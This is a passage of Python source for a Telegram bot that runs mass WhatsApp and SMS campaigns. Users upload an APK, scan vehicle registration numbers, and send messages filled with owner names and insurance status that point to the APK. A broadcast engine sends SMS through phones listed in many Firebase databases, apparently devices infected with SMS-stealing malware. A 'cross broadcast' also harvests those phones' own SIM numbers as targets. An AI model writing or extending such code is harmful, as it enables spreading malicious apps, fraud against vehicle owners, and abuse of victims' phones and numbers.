        f"🆔 <b>ID:</b> <code>{uid}</code>\n\n"
        f"📱 <b>WhatsApp Status</b>\n   {status_line}\n\n"
        f"💰 <b>WA Credits:</b> {user['wa_credits']}\n"
        f"📤 <b>Sent:</b> {user['wa_total_sent']}\n"
        f"❌ <b>Failed:</b> {user['wa_total_failed']}\n"
        f"📋 <b>Tasks:</b> {user['wa_total_tasks']}\n\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "📌 <b>Setup Steps:</b>\n"
        "1️⃣ Connect WhatsApp (QR)\n"
        "2️⃣ Upload APK file\n"
        "3️⃣ Pick template or custom\n"
        "4️⃣ Start RC scan\n"
        + endbox()
    )
    try:
        await cq.message.edit_text(text, reply_markup=kb_wa_main(wa_auth),
                                   parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data == "wa:auth")
async def cb_wa_auth(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    user = await DB.get_user(uid)
    if user["wa_authenticated"]:
        await cq.answer("✅ Already connected", show_alert=True)
        return
    if not HAS_PLAYWRIGHT:
        await cq.answer("❌ Playwright not installed", show_alert=True)
        return
    await cq.answer("🔄 Generating QR...")
    try:
        await cq.message.edit_text(
            box("🔐 WHATSAPP LOGIN") + "\n"
            "📲 <b>Connecting to WhatsApp Web...</b>\n\n"
            "⏳ Starting browser context...\n"
            "🔄 Loading WhatsApp Web...\n"
            "📸 Generating QR code...\n\n"
            "<i>Please wait 10-15 seconds...</i>\n" + endbox(),
            parse_mode="HTML")
    except TelegramBadRequest:
        pass
    qr_path = await WA.generate_qr(uid)
    if qr_path == "ALREADY_AUTH":
        await bot.send_message(uid,
            box("✅ ALREADY CONNECTED") + "\n"
            "Your WhatsApp session is active.\n" + endbox(),
            parse_mode="HTML")
        return
    if qr_path and os.path.exists(qr_path):
        try:
            from aiogram.types import FSInputFile
            await bot.send_photo(uid, FSInputFile(qr_path),
                caption=(
                    "📷 <b>SCAN THIS QR CODE</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
                    "<b>Steps:</b>\n"
                    "1️⃣ Open WhatsApp on your phone\n"
                    "2️⃣ Menu → Linked Devices\n"
                    "3️⃣ Link a Device\n"
                    "4️⃣ Scan this QR\n\n"
                    f"⏳ <b>Waiting for authentication...</b>\n"
                    f"<i>QR expires in {WA_QR_TIMEOUT}s</i>"
                ),
                parse_mode="HTML")
        except Exception as e:
            log.error(f"QR send fail: {e}")
            await bot.send_message(uid, f"❌ QR send failed: {e}")
    else:
        await bot.send_message(uid,
            box("❌ QR FAILED") + "\n"
            "Please try again.\n" + endbox(),
            parse_mode="HTML")


@R.callback_query(F.data == "wa:logout")
async def cb_wa_logout(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    await DB.update_user(uid, wa_authenticated=0, wa_session_path="")
    await WA._close_context(uid)
    await cq.answer("🔓 Logged out", show_alert=True)
    try:
        await cq.message.edit_text(
            box("🔓 LOGGED OUT") + "\n"
            "WhatsApp session cleared.\n"
            "Use 🔐 Connect WhatsApp to reconnect.\n" + endbox(),
            parse_mode="HTML")
    except TelegramBadRequest:
        pass


@R.callback_query(F.data == "wa:apk")
async def cb_wa_apk(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.wa_apk)
    await cq.message.edit_text(
        box("📱 UPLOAD APK") + "\n"
        "Send .apk file (max 50 MB).\n"
        "This APK will be mentioned in messages.\n\n"
        "Type /cancel to abort.\n" + endbox(),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "wa:presets")
async def cb_wa_presets(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    user = await DB.get_user(uid)
    cur = user["wa_custom_message"] or "Default preset"
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✏️ Custom Message", callback_data="wa:custom")],
        [InlineKeyboardButton(text="♻️ Reset to Default", callback_data="wa:reset_msg")],
        [InlineKeyboardButton(text="🔙 Back", callback_data="cc:wa")],
    ])
    try:
        await cq.message.edit_text(
            box("💬 MESSAGE PRESETS") + "\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"📝 <b>Current:</b> {html.escape(cur[:200])}\n\n"
            "Placeholders:\n"
            "• <code>{rc_number}</code> — vehicle\n"
            "• <code>{owner_name}</code> — owner\n"
            "• <code>{insurance_status}</code> — insurance\n"
            "• <code>{apk_link}</code> — APK info\n"
            + endbox(), reply_markup=kb, parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data == "wa:custom")
async def cb_wa_custom(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await state.set_state(S.wa_custom)
    await cq.message.edit_text(
        box("✏️ CUSTOM MESSAGE") + "\n"
        "Send your custom message.\n\n"
        "Placeholders: {rc_number}, {owner_name}, {insurance_status}, {apk_link}\n"
        "Type /cancel to abort.\n" + endbox(),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "wa:reset_msg")
async def cb_wa_reset(cq: CallbackQuery, state: FSMContext, bot: Bot):
    await DB.update_user(cq.from_user.id, wa_custom_message="")
    await cq.answer("♻️ Reset", show_alert=True)
    await cb_wa_presets(cq, state, bot)


@R.callback_query(F.data == "wa:scan")
async def cb_wa_scan(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    user = await DB.get_user(uid)
    if not user["wa_authenticated"]:
        await cq.answer("❌ Connect WhatsApp first!", show_alert=True)
        return
    if user["wa_credits"] < WA_CREDITS_PER_SEND:
        await cq.answer("❌ Not enough WA credits!", show_alert=True)
        return
    await state.set_state(S.wa_rc)
    await cq.message.edit_text(
        box("🔍 RC SCAN START") + "\n"
        "Enter starting RC number:\n\n"
        "<b>Format:</b> <code>MH12AB1234</code>\n"
        "<b>Examples:</b>\n"
        "• <code>MH12DE1433</code>\n"
        "• <code>UP15DM3100</code>\n\n"
        "<i>Type /cancel to abort</i>\n" + endbox(),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "wa:tasks")
async def cb_wa_tasks(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    tasks = await DB.get_user_wa_tasks(uid, 10)
    if not tasks:
        await cq.message.edit_text(
            box("📋 MY WA TASKS") + "\n"
            "📭 No tasks yet.\n" + endbox(),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🔙 Back", callback_data="cc:wa")]]),
            parse_mode="HTML")
        await cq.answer()
        return
    emoji_map = {"pending": "⏳", "scanning": "🔍", "sending": "📤",
                 "completed": "✅", "failed": "❌"}
    lines = [box("📋 MY WA TASKS"), ""]
    for t in tasks:
        ic = emoji_map.get(t["status"], "❓")
        lines.append(
            f"{ic} <code>{t['task_id'][:20]}...</code>\n"
            f"   📍 {t['rc_start']} (+{t['count']})\n"
            f"   📤 {t['sent']} | ❌ {t['failed']}")
    lines.append("")
    lines.append(endbox())
    await cq.message.edit_text("\n".join(lines),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔙 Back", callback_data="cc:wa")]]),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "wa:stats")
async def cb_wa_stats(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    user = await DB.get_user(uid)
    total = user["wa_total_sent"] + user["wa_total_failed"]
    rate = (user["wa_total_sent"] / total * 100) if total > 0 else 0
    try:
        await cq.message.edit_text(
            box("📊 WA STATS") + "\n"
            f"👤 @{html.escape(user['username'] or 'unknown')}\n"
            f"📲 Auth: {'✅ Connected' if user['wa_authenticated'] else '🔴 Not Connected'}\n"
            f"💰 WA Credits: {user['wa_credits']}\n"
            f"📤 Sent: {user['wa_total_sent']}\n"
            f"❌ Failed: {user['wa_total_failed']}\n"
            f"📈 Success Rate: {rate:.1f}%\n"
            f"📋 Total Tasks: {user['wa_total_tasks']}\n"
            + endbox(),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🔙 Back", callback_data="cc:wa")]]),
            parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


# ── Admin WA handlers ──────────────────────────────────────
@R.callback_query(F.data == "adm:wa_monitor")
async def cb_wa_monitor(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫 Admin only!", show_alert=True)
        return
    users = await DB.get_all_users()
    auth_count = sum(1 for u in users if u["wa_authenticated"])
    active_ctx = WA.active_count()
    tasks = await DB.get_all_wa_tasks(5)
    total_sent = sum(u["wa_total_sent"] for u in users)
    total_failed = sum(u["wa_total_failed"] for u in users)

    lines = [
        box("📲 WHATSAPP MONITOR"),
        "💎 <b>Global WhatsApp Overview</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n",
        "📊 <b>System Stats</b>",
        f"👥 Total Users: {len(users):,}",
        f"📱 Authenticated: {auth_count:,}",
        f"🟢 Active Contexts: {active_ctx} / {WA_MAX_CONTEXTS}",
        f"📤 Total Sent: {total_sent:,}",
        f"❌ Total Failed: {total_failed:,}\n",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        "📋 <b>Recent Tasks:</b>",
    ]
    for t in tasks[:5]:
        lines.append(
            f"• {t['task_id'][:18]}... — {t['sent']}/{t['failed']}")
    if not tasks:
        lines.append("<i>No tasks yet</i>")
    lines.append(endbox())

    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔄 Refresh", callback_data="adm:wa_monitor"),
         InlineKeyboardButton(text="👥 Users", callback_data="adm:wa_users")],
        [InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")],
    ])
    try:
        await cq.message.edit_text("\n".join(lines), reply_markup=kb, parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data == "adm:wa_users")
async def cb_wa_users(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    users = await DB.get_all_users()
    auth = [u for u in users if u["wa_authenticated"]][:20]
    noauth = [u for u in users if not u["wa_authenticated"]][:10]
    lines = [box("👥 ALL USERS WA STATUS"), ""]
    lines.append(f"🟢 <b>Authenticated ({sum(1 for u in users if u['wa_authenticated'])}):</b>")
    for u in auth:
        lines.append(f"• <code>{u['uid']}</code> @{html.escape(u['username'] or '?')} — {u['wa_total_sent']} sent · 💰{u['wa_credits']}")
    lines.append(f"\n🔴 <b>Not Authenticated ({sum(1 for u in users if not u['wa_authenticated'])}):</b>")
    for u in noauth:
        lines.append(f"• <code>{u['uid']}</code> @{html.escape(u['username'] or '?')}")
    lines.append("")
    lines.append(endbox())
    try:
        await cq.message.edit_text("\n".join(lines),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🔄 Refresh", callback_data="adm:wa_users")],
                [InlineKeyboardButton(text="🔙 Back", callback_data="adm:wa_monitor")]]),
            parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data == "adm:wa_bcast")
async def cb_wa_bcast(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    users = await DB.get_all_users()
    auth_count = sum(1 for u in users if u["wa_authenticated"])
    await state.set_state(S.wa_bcast_msg)
    await cq.message.edit_text(
        box("💬 WA BROADCAST-ALL") + "\n"
        f"📱 Authenticated users: {auth_count}\n\n"
        "Send message to broadcast to all authenticated users' WhatsApp.\n"
        "Type /cancel to abort.\n" + endbox(),
        parse_mode="HTML")
    await cq.answer()


# ── Admin actions ──────────────────────────────────────────
@R.callback_query(F.data == "adm:users")
async def cb_adm_users(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    users = await DB.get_all_users()
    lines = [box("ALL USERS"), f"👥 Total: {len(users):,}\n"]
    for u in users[:25]:
        s = "🚫" if u["banned"] else "✅"
        lines.append(f"{s} <code>{u['uid']}</code> — @{html.escape(u['username'] or '?')}")
    if len(users) > 25:
        lines.append(f"... +{len(users)-25} more")
    lines.append(endbox())
    try:
        await cq.message.edit_text("\n".join(lines),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🔄 Refresh", callback_data="adm:users")],
                [InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")]]),
            parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data == "adm:settings")
async def cb_adm_settings(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    on = (await DB.get_setting("bot_on", "1")) == "1"
    t = (box("ADMIN SETTINGS") + "\n"
         f"🤖 Bot: {'🟢 ON' if on else '🔴 OFF'}\n\n"
         "/addadmin /deladmin /ban /unban /togglebot /gcast\n"
         "/wa_credits &lt;uid&gt; &lt;amt&gt;\n"
         + endbox())
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔴 Turn OFF" if on else "🟢 Turn ON",
                              callback_data="adm:toggle_bot")],
        [InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")],
    ])
    try:
        await cq.message.edit_text(t, reply_markup=kb, parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await cq.answer()


@R.callback_query(F.data == "adm:toggle_bot")
async def cb_adm_toggle(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    cur = (await DB.get_setting("bot_on", "1")) == "1"
    await DB.set_setting("bot_on", "0" if cur else "1")
    await cq.answer("Toggled!", show_alert=True)
    await cb_adm_settings(cq, state, bot)


@R.callback_query(F.data == "adm:cross")
async def cb_adm_cross(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    await state.update_data(
        bc_data_id=None, bc_tpl_id=None,
        bc_fb_urls=await DB.get_unique_all_urls(), bc_is_cross=True)
    await state.set_state(S.repeat_count)
    await cq.message.edit_text(
        box("CROSS BROADCAST") + "\n"
        "🔀 All user firebases se device numbers collect honge.\n"
        "Pehle: har number ko kitne SMS? (1-50)\n" + endbox(),
        reply_markup=kb_back_cc(True), parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "adm:state")
async def cb_adm_state(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    states = ["Maharashtra", "Delhi", "Uttar Pradesh", "Karnataka",
              "Tamil Nadu", "Gujarat", "Rajasthan", "West Bengal",
              "Madhya Pradesh", "Bihar", "Punjab", "Haryana",
              "Kerala", "Telangana", "Andhra Pradesh", "Odisha"]
    rows = []
    for i in range(0, len(states), 2):
        row = [InlineKeyboardButton(text=states[i], callback_data=f"st:{states[i]}")]
        if i + 1 < len(states):
            row.append(InlineKeyboardButton(text=states[i+1],
                                             callback_data=f"st:{states[i+1]}"))
        rows.append(row)
    rows.append([InlineKeyboardButton(text="🔙 Back", callback_data="cc:main")])
    await cq.message.edit_text(
        box("STATE BROADCAST") + "\n"
        "🗺️ State select karein:\n" + endbox(),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
        parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data.startswith("st:"))
async def cb_state_selected(cq: CallbackQuery, state: FSMContext, bot: Bot):
    if not await DB.is_admin(cq.from_user.id):
        await cq.answer("🚫", show_alert=True)
        return
    state_name = cq.data.split(":", 1)[1]
    await state.update_data(state_target=state_name)
    await state.set_state(S.repeat_count)
    await cq.message.edit_text(
        box("STATE BROADCAST") + "\n"
        f"🗺️ State: <b>{state_name}</b>\n\n"
        "📨 Har number ko kitne SMS? (1-50)\n" + endbox(),
        parse_mode="HTML")
    await cq.answer()


# ── Broadcast confirm callbacks ────────────────────────────
@R.callback_query(F.data == "bc:send")
async def cb_bc_send(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    p = _PENDING_START.pop(uid, None)
    if not p:
        await cq.answer("⚠️ Data missing, restart.", show_alert=True)
        return
    rows = p.get("pre_rows")
    tpl = p.get("pre_tpl")
    if not rows or not tpl:
        if p["data_id"] and p["tpl_id"]:
            data = await DB.get_data(p["data_id"])
            tpl_db = await DB.get_template(p["tpl_id"])
            if data and tpl_db:
                rows = data["rows"]
                tpl = tpl_db
    if not rows or not tpl:
        await cq.answer("❌ Data/template missing!", show_alert=True)
        return
    await cq.answer("🚀 Starting...")
    await state.clear()
    asyncio.create_task(run_broadcast(
        bot, uid, rows, tpl, p["devices"], p["count"],
        cq.message, p["is_admin"]))


@R.callback_query(F.data == "bc:schedule")
async def cb_bc_schedule(cq: CallbackQuery, state: FSMContext, bot: Bot):
    uid = cq.from_user.id
    p = _PENDING_START.pop(uid, None)
    if not p:
        await cq.answer("⚠️ Restart needed.", show_alert=True)
        return
    rows = p.get("pre_rows") or []
    tpl = p.get("pre_tpl") or {}
    filename = "state_or_cross"
    if p["data_id"]:
        d = await DB.get_data(p["data_id"])
        if d:
            rows = d["rows"]
            filename = d["filename"]
    if p["tpl_id"]:
        t = await DB.get_template(p["tpl_id"])
        if t:
            tpl = t
    await state.update_data(
        sched_rows=rows, sched_filename=filename,
        sched_tpl_name=tpl.get("name", "template"),
        sched_tpl_body=tpl.get("body", "{NUMBER}"),
        sched_fb_urls=p["fb_urls"], sched_count=p["count"])
    await state.set_state(S.schedule_time)
    await cq.message.edit_text(
        box("SCHEDULE BROADCAST") + "\n"
        f"📄 {html.escape(filename)}\n"
        f"📊 {len(rows)} rows × {p['count']}\n\n"
        "🕐 <b>Time bhejo 24h IST me:</b>\n"
        "• 8:30 → morning\n• 20:30 → evening\n\n"
        "<i>Cancel: <code>cancel</code></i>\n" + endbox(),
        reply_markup=kb_back_cc(await DB.is_admin(uid)), parse_mode="HTML")
    await cq.answer()


@R.callback_query(F.data == "bc:cancel")
async def cb_bc_cancel(cq: CallbackQuery, state: FSMContext, bot: Bot):
    _PENDING_START.pop(cq.from_user.id, None)
    await state.clear()
    await cq.message.edit_text("Cancelled.")
    await cq.answer()
    await cq.bot.send_message(cq.from_user.id, "Menu:",
        reply_markup=kb_reply(await DB.is_admin(cq.from_user.id)))


# ══════════════════════════════════════════════════════════════
#  BROADCAST ENGINE
# ══════════════════════════════════════════════════════════════
async def run_broadcast(bot: Bot, uid: int, rows: list[dict], tpl: dict,
                         devices: list, count: int, status_msg: Message,
                         is_admin: bool, schedule_id: Optional[int] = None):
    total_numbers = len(rows)
    total_sms = total_numbers * count
    job = {"cancelled": False, "sent": 0, "failed": 0, "total": total_sms,
           "started": time.time(), "done": False}
    JOBS[uid] = job

    if schedule_id:
        await DB.mark_schedule(schedule_id, "running", started_at=int(time.time()))

    capacity = len(devices) * CAPACITY_PER_DEVICE
    if capacity < total_sms:
        max_rows = capacity // count if count > 0 else 0
        rows = rows[:max_rows]
        total_numbers = len(rows)
        total_sms = total_numbers * count
        job["total"] = total_sms

    sem = asyncio.Semaphore(SEND_CONCURRENCY)
    body = tpl.get("body", "")
    last_edit = [0.0]

    async def send_one(idx: int, row: dict, repeat: int):
        if job["cancelled"]:
            return
        number = row.get("number") or row.get("phone") or row.get("PHONE") or ""
        if not number:
            job["failed"] += 1
            return
        rendered = render_template(body, row)
        sms = strip_html_for_sms(rendered)
        if not sms:
            job["failed"] += 1
            return
        fb_url, dev_id, sims = devices[(idx * count + repeat) % len(devices)]
        slots = [s.get("simSlotIndex", 0) for s in sims] if sims else [0]
        if not slots:
            slots = [0]
        async with sem:
            if job["cancelled"]:
                return
            ok = False
            for slot in slots[:2]:
                ok = await FB.send(fb_url, dev_id, slot, number, sms)
                if ok:
                    break
            if ok:
                job["sent"] += 1
            else:
                job["failed"] += 1
        await asyncio.sleep(0.03)

    tasks = []
    for i, row in enumerate(rows):
        for r in range(count):
            tasks.append(asyncio.create_task(send_one(i, row, r)))

    async def progress_loop():
        while any(not t.done() for t in tasks):
            await asyncio.sleep(0.6)
            now = time.time()
            if now - last_edit[0] < PROGRESS_INTERVAL:
                continue
            last_edit[0] = now
            done = job["sent"] + job["failed"]
            pct = int(100 * done / total_sms) if total_sms else 0
            bar = "🟩" * (pct // 10) + "⬜" * (10 - pct // 10)
            elapsed = int(now - job["started"])
            eta = int((elapsed / done) * (total_sms - done)) if done > 0 else 0
            nums_done = done // count if count else 0
            try:
                await status_msg.edit_text(
                    box("BROADCAST LIVE") + "\n"
                    f"{bar} <b>{pct}%</b>\n\n"
                    f"✅ <b>Sent:</b> {job['sent']:,} SMS\n"
                    f"❌ <b>Failed:</b> {job['failed']:,} SMS\n"
                    f"📱 <b>Numbers:</b> {nums_done:,} / {total_numbers:,} (×{count})\n"
                    f"📊 <b>Progress:</b> {done:,} / {total_sms:,}\n"
                    f"⏱ <b>ETA:</b> {eta//60}m {eta%60}s\n"
                    f"{'⏸ STOPPING...' if job['cancelled'] else '⚡ Running...'}\n"
                    + endbox(), parse_mode="HTML",
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                        [InlineKeyboardButton(text="⏸ Stop", callback_data="cc:stop")]]))
            except TelegramBadRequest:
                pass

    prog_task = asyncio.create_task(progress_loop())
    await asyncio.gather(*tasks, return_exceptions=True)
    await prog_task
    job["done"] = True
    elapsed = int(time.time() - job["started"])
    stopped = job["cancelled"]

    if schedule_id:
        await DB.mark_schedule(schedule_id,
            "done" if not stopped else "stopped",
            sent=job["sent"], failed=job["failed"],
            ended_at=int(time.time()))

    final = (
        box("BROADCAST COMPLETE" + (" (STOPPED)" if stopped else "")) + "\n"
        f"✅ Sent: <b>{job['sent']:,}</b> SMS\n"
        f"❌ Failed: <b>{job['failed']:,}</b> SMS\n"
        f"📊 Total: <b>{total_sms:,}</b> ({total_numbers:,} × {count})\n"
        f"⏱ Duration: <b>{elapsed//60}m {elapsed%60}s</b>\n"
        f"🕐 {ist_now()}\n" + endbox())
    try:
        await status_msg.edit_text(final, parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🏠 Main Menu", callback_data="cc:main")]]))
    except TelegramBadRequest:
        pass
    JOBS.pop(uid, None)


# ══════════════════════════════════════════════════════════════
#  SCHEDULE WORKER
# ══════════════════════════════════════════════════════════════
async def schedule_worker(bot: Bot):
    while True:
        try:
            now = int(time.time())
            due = await DB.get_due_schedules(now)
            for sc in due:
                await DB.mark_schedule(sc["id"], "running")
                uid = sc["uid"]
                is_admin = await DB.is_admin(uid)
                tpl = {"name": sc["template_name"], "body": sc["template_body"]}
                fb_urls = sc["firebase_urls"]
                rows = sc["rows"]
                count = sc["sms_per_number"] or 1
                try:
                    notify = await bot.send_message(uid,
                        box("SCHEDULED BROADCAST") + "\n"
                        f"📄 {html.escape(sc['filename'])}\n"
                        f"📊 {len(rows):,} × {count} SMS\n" + endbox(),
                        parse_mode="HTML")
                    devices, _ = await scan_firebases(fb_urls)
                    if not devices:
                        await notify.edit_text("❌ No devices online.")
                        await DB.mark_schedule(sc["id"], "failed",
                                               ended_at=int(time.time()))
                        continue
                    asyncio.create_task(run_broadcast(
                        bot, uid, rows, tpl, devices, count, notify,
                        is_admin, schedule_id=sc["id"]))
                except Exception as ex:
                    log.error(f"sched {sc['id']}: {ex}")
                    await DB.mark_schedule(sc["id"], "failed",
                                           ended_at=int(time.time()))
        except Exception as ex:
            log.error(f"schedule_worker: {ex}")
        await asyncio.sleep(20)


# ══════════════════════════════════════════════════════════════
#  REPEAT COUNT → PRE-FLIGHT
# ══════════════════════════════════════════════════════════════
async def after_repeat_count(bot: Bot, msg: Message, uid: int,
                              is_admin: bool, count: int,
                              state_data: dict):
    # State branch
    if state_data.get("state_target"):
        st_name = state_data["state_target"]
        all_data_rows = []
        async with DB._c.execute("SELECT rows_json FROM uploaded_data") as cur:
            for r in await cur.fetchall():
                rs = json.loads(r["rows_json"] or "[]")
                for row in rs:
                    if any(st_name.lower() in str(v).lower() for v in row.values()):
                        all_data_rows.append(row)
        if not all_data_rows:
            await msg.answer(f"❌ {st_name} ke liye koi data nahi mila.")
            return
        random.shuffle(all_data_rows)
        rows = all_data_rows[:1000]
        tpl = await DB.get_active_template(uid) or {"name": "State", "body": "{NUMBER}"}
        fb_urls = await DB.get_unique_all_urls()
        devices, online = await scan_firebases(fb_urls)
        _PENDING_START[uid] = {
            "data_id": None, "tpl_id": None, "fb_urls": fb_urls,
            "count": count, "devices": devices, "is_admin": True,
            "pre_rows": rows, "pre_tpl": tpl,
        }
        await msg.answer(
            box("STATE BROADCAST SUMMARY") + "\n"
            f"🗺️ State: <b>{st_name}</b>\n"
            f"📊 Selected: {len(rows)} numbers\n"
            f"📨 SMS per Number: {count}\n"
            f"📌 Total: {len(rows)*count:,} SMS\n"
            f"📱 Devices: {online:,}\n" + endbox(),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="✅ Send Now", callback_data="bc:send")],
                [InlineKeyboardButton(text="❌ Cancel", callback_data="bc:cancel")]]))
        return

    if state_data.get("bc_is_cross"):
        devices_all = []
        for url in state_data.get("bc_fb_urls", []):
            clients = await FB.get_clients(url)
            for dev_id, dd in clients.items():
                if dev_online(dd):
                    sims = dd.get("sims", []) if isinstance(dd, dict) else []
                    devices_all.append((url, dev_id, sims))
        phones = []
        for _, _, sims in devices_all:
            for s in sims:
                ph = norm_phone(s.get("phoneNumber", ""))
                if ph:
                    phones.append(ph)
        phones = list(set(phones))
        tpl = await DB.get_active_template(uid) or {"name": "Cross", "body": "{NUMBER}"}
        _PENDING_START[uid] = {
            "data_id": None, "tpl_id": None, "fb_urls": state_data["bc_fb_urls"],
            "count": count, "devices": devices_all, "is_admin": True,
            "pre_rows": [{"number": p, "phone": p} for p in phones],
            "pre_tpl": tpl,
        }
        await msg.answer(
            box("CROSS BROADCAST SUMMARY") + "\n"
            f"📱 Devices: {len(devices_all)}\n"
            f"📊 Numbers: {len(phones)}\n"
            f"📨 SMS per Number: {count}\n"
            f"📌 Total: {len(phones)*count:,}\n" + endbox(),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="✅ Send Now", callback_data="bc:send")],
                [InlineKeyboardButton(text="❌ Cancel", callback_data="bc:cancel")]]))
        return

    # Normal broadcast
    data_id = state_data.get("bc_data_id")
    tpl_id = state_data.get("bc_tpl_id")
    data = await DB.get_data(data_id)
    tpl = await DB.get_template(tpl_id)
    fb_urls = state_data.get("bc_fb_urls", [])
    if not data or not tpl:
        await msg.answer("❌ Data/template missing.")
        return
    if not fb_urls:
        await msg.answer("❌ No firebase.")
        return
    wait = await msg.answer(box("PRE-FLIGHT SCAN") + "\n📡 Scanning hubs...\n" + endbox(),
                            parse_mode="HTML")
    last = [0.0]

    async def prog(s, t):
        now = time.time()
        if now - last[0] < PROGRESS_INTERVAL and s < t:
            return
        last[0] = now
        pct = int(100 * s / t) if t else 0
        try:
            await wait.edit_text(
                box("PRE-FLIGHT SCAN") + "\n"
                f"📡 {pct}% · {s:,}/{t:,} hubs\n" + endbox(), parse_mode="HTML")
        except TelegramBadRequest:
            pass

    devices, online = await scan_firebases(fb_urls, prog)
    try:
        await wait.delete()
    except Exception:
        pass
    capacity = online * CAPACITY_PER_DEVICE
    total_required = data["row_count"] * count
    verified = capacity >= total_required
    processable_rows = min(data["row_count"], capacity // count) if count > 0 else 0
    processable_sms = processable_rows * count
    remaining = max(0, capacity - processable_sms)

    if capacity == 0:
        await msg.answer(box("PRE-FLIGHT FAILED") + "\n❌ No online devices.\n" + endbox(),
                         reply_markup=kb_back_cc(is_admin), parse_mode="HTML")
        return
    check = ("✅ <b>CAPACITY VERIFIED</b>\nCapacity sufficient hai."
             if verified else
             "⚠️ <b>CAPACITY LIMITED</b>\nOnly first rows will send.")
    summary = (
        box("BROADCAST PRE-FLIGHT") + "\n"
        f"• <b>File:</b> {html.escape(data['filename'])}\n"
        f"• <b>Template:</b> {html.escape(tpl['name'])}\n"
        f"• <b>Rows:</b> {data['row_count']:,}\n"
        f"• <b>SMS/Number:</b> {count}\n"
        f"• <b>Total SMS:</b> {total_required:,}\n\n"
        "<b>System</b>\n"
        f"• <b>Firebases:</b> {len(fb_urls):,}\n"
        f"• <b>Devices:</b> {online:,}\n"
        f"• <b>Capacity:</b> {capacity:,}\n\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"{check}\n\n"
        f"✅ <b>Processable:</b> {processable_rows:,} × {count} = {processable_sms:,}\n"
        f"🟢 <b>Remaining:</b> {remaining:,}\n" + endbox())
    _PENDING_START[uid] = {
        "data_id": data["id"], "tpl_id": tpl["id"], "fb_urls": fb_urls,
        "count": count, "devices": devices, "is_admin": is_admin,
    }
    await msg.answer(summary, parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="✅ Send Now", callback_data="bc:send"),
             InlineKeyboardButton(text="🕐 Schedule", callback_data="bc:schedule")],
            [InlineKeyboardButton(text="❌ Cancel", callback_data="bc:cancel")]]))


# ══════════════════════════════════════════════════════════════
#  TEXT HANDLER
# ══════════════════════════════════════════════════════════════
@R.message(F.text)
async def handle_text(msg: Message, state: FSMContext, bot: Bot):
    uid = msg.from_user.id
